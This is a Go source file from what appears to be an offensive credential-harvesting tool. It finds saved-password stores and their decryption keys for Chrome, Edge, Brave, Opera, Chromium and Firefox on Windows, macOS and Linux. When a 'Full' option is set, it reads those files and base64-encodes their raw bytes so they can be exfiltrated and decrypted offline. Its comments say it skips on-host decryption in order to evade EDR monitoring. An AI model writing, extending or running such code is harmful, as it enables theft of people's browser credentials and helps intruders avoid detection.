package harvest

import (
	"context"
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
)

// maxBrowserStoreBytes caps the raw store bytes we will exfiltrate per file when
// Full is set. Chrome "Login Data" and Firefox key4.db are small; a larger file
// is reported by path only.
const maxBrowserStoreBytes = 25 * 1024 * 1024

// collectBrowser locates browser credential stores. It deliberately does NOT
// decrypt: on-host decryption means DPAPI (Windows), Keychain (macOS, may pop a
// GUI prompt) or libsecret (Linux) calls that EDR watches for. Instead it
// reports the encrypted stores and, when Full is set, attaches their raw bytes
// (base64) so the operator can decrypt offline (e.g. firefox_decrypt, DPAPI
// tooling). This keeps the host-side footprint to plain file reads.
func collectBrowser(ctx context.Context, opt Options) ([]Finding, error) {
	home := homeDir()
	if home == "" {
		return nil, nil
	}
	var out []Finding

	// Chromium-family: each profile has an encrypted "Login Data" SQLite DB; the
	// wrapping key lives in "Local State" (needed for offline decryption).
	for _, base := range chromiumUserDataDirs(home) {
		if err := ctx.Err(); err != nil {
			return out, err
		}
		localState := filepath.Join(base, "Local State")
		if fileExists(localState) {
			out = append(out, browserFinding("chromium_local_state", localState,
				"wrapping key for Login Data (offline decrypt)", opt))
		}
		for _, profile := range chromiumProfiles(base) {
			for _, db := range []string{"Login Data", "Web Data"} {
				p := filepath.Join(profile, db)
				if fileExists(p) {
					out = append(out, browserFinding("chromium_login_db", p,
						"encrypted credential store — decrypt offline", opt))
				}
			}
		}
	}

	// Firefox-family: logins.json (encrypted) + key4.db (the key). Both are
	// needed for offline decryption with tools like firefox_decrypt.
	for _, prof := range firefoxProfiles(home) {
		if err := ctx.Err(); err != nil {
			return out, err
		}
		for _, name := range []string{"logins.json", "key4.db", "key3.db", "signons.sqlite"} {
			p := filepath.Join(prof, name)
			if fileExists(p) {
				out = append(out, browserFinding("firefox_login_store", p,
					"encrypted logins/key store — decrypt offline", opt))
			}
		}
	}

	return out, nil
}

// browserFinding builds an encrypted-store finding, attaching raw bytes only
// when Full is set and the file is within the size cap.
func browserFinding(typ, path, detail string, opt Options) Finding {
	fi, _ := os.Stat(path)
	size := int64(0)
	if fi != nil {
		size = fi.Size()
	}
	f := Finding{
		Collector: CollectorBrowser,
		Type:      typ,
		Path:      path,
		Encrypted: true,
		Preview:   fmt.Sprintf("encrypted store, %d bytes", size),
		Detail:    detail,
	}
	if opt.Full {
		if size > maxBrowserStoreBytes {
			f.Detail = detail + fmt.Sprintf(" (too large to exfil: %d bytes; fetch via download)", size)
		} else if data, err := os.ReadFile(path); err == nil {
			f.Value = "base64:" + base64.StdEncoding.EncodeToString(data)
		}
	}
	return f
}

// chromiumUserDataDirs returns candidate "User Data" roots for Chromium-family
// browsers on the current OS.
func chromiumUserDataDirs(home string) []string {
	var roots []string
	add := func(parts ...string) { roots = append(roots, filepath.Join(parts...)) }

	switch runtime.GOOS {
	case "windows":
		local := os.Getenv("LOCALAPPDATA")
		roaming := os.Getenv("APPDATA")
		if local == "" {
			local = filepath.Join(home, "AppData", "Local")
		}
		if roaming == "" {
			roaming = filepath.Join(home, "AppData", "Roaming")
		}
		add(local, "Google", "Chrome", "User Data")
		add(local, "Microsoft", "Edge", "User Data")
		add(local, "BraveSoftware", "Brave-Browser", "User Data")
		add(local, "Chromium", "User Data")
		add(roaming, "Opera Software", "Opera Stable")
	case "darwin":
		app := filepath.Join(home, "Library", "Application Support")
		add(app, "Google", "Chrome")
		add(app, "Microsoft Edge")
		add(app, "BraveSoftware", "Brave-Browser")
		add(app, "Chromium")
	default: // linux and other unix
		cfg := filepath.Join(home, ".config")
		add(cfg, "google-chrome")
		add(cfg, "microsoft-edge")
		add(cfg, "BraveSoftware", "Brave-Browser")
		add(cfg, "chromium")
	}
	return roots
}

// chromiumProfiles returns the profile directories under a "User Data" root that
// actually exist (Default, Profile 1, ...).
func chromiumProfiles(base string) []string {
	entries, err := os.ReadDir(base)
	if err != nil {
		return nil
	}
	var out []string
	for _, e := range entries {
		if !e.IsDir() {
			continue
		}
		n := e.Name()
		if n == "Default" || strings.HasPrefix(n, "Profile ") {
			out = append(out, filepath.Join(base, n))
		}
	}
	return out
}

// firefoxProfiles returns Firefox profile directories on the current OS.
func firefoxProfiles(home string) []string {
	var roots []string
	switch runtime.GOOS {
	case "windows":
		roaming := os.Getenv("APPDATA")
		if roaming == "" {
			roaming = filepath.Join(home, "AppData", "Roaming")
		}
		roots = append(roots, filepath.Join(roaming, "Mozilla", "Firefox", "Profiles"))
	case "darwin":
		roots = append(roots, filepath.Join(home, "Library", "Application Support", "Firefox", "Profiles"))
	default:
		roots = append(roots, filepath.Join(home, ".mozilla", "firefox"))
	}

	var profiles []string
	for _, root := range roots {
		entries, err := os.ReadDir(root)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if e.IsDir() {
				profiles = append(profiles, filepath.Join(root, e.Name()))
			}
		}
	}
	return profiles
}
